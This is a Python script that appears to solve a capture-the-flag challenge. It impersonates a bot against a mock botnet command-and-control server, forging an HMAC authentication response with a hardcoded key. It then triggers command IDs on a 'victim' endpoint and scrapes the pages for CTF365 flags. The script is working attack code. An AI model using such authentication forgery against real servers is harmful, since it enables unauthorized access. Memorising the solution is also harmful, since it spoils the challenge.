#!/usr/bin/env python3
import hashlib, hmac, json, re, subprocess, time
C = 'http://89.108.116.126:8104'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'
KEY = bytes.fromhex('584453851f29430a4b3310a1287c59549e37d4ceb305a50b685515d2ef62bc10')
FLAG = re.compile(r'CTF365\{[^}]{1,200}\}')

def req(method, path, obj=None, form=None, token=None):
    cmd = ['curl','-sS','--compressed','-m','20','-A',UA,'-X',method,C+path,'-H','Accept: application/json,*/*']
    if token: cmd += ['-H','Authorization: Bearer '+token]
    if obj is not None: cmd += ['-H','Content-Type: application/json','-d',json.dumps(obj)]
    if form is not None: cmd += ['-H','Content-Type: application/x-www-form-urlencoded','--data',form]
    return subprocess.run(cmd, capture_output=True, text=True, errors='replace').stdout

reg = json.loads(req('POST','/api/register',{'bot_id':'tb01'}))
ch = reg['challenge']
auth = json.loads(req('POST','/api/auth',{'bot_id':'tb01','challenge':ch,
        'response': hmac.new(KEY, bytes.fromhex(ch), hashlib.sha256).hexdigest()}))
panel, tok = auth['operator_panel'], auth['session_token']
for cmd_id in ['0x42','0x01','0x02','0x03','0x04','0x05']:
    req('POST', panel+'/victim/tb01/execute', form='cmd_id='+cmd_id)
    time.sleep(0.4)
time.sleep(6)
d = req('GET', panel+'/victim/tb01', token=tok)
i = d.find('История и результаты')
seg = re.sub(r'\s+',' ', re.sub(r'<[^>]+>',' ', d[i:i+4000]))
print('история:', seg[:600])
for m in FLAG.finditer(d): print('!!! ФЛАГ:', m.group(0))
for p in ['/api/result','/api/data']:
    o = req('GET', p+'?bot_id=tb01', token=tok)
    print(p, '->', o[:200])
    for m in FLAG.finditer(o): print('!!! ФЛАГ:', m.group(0))
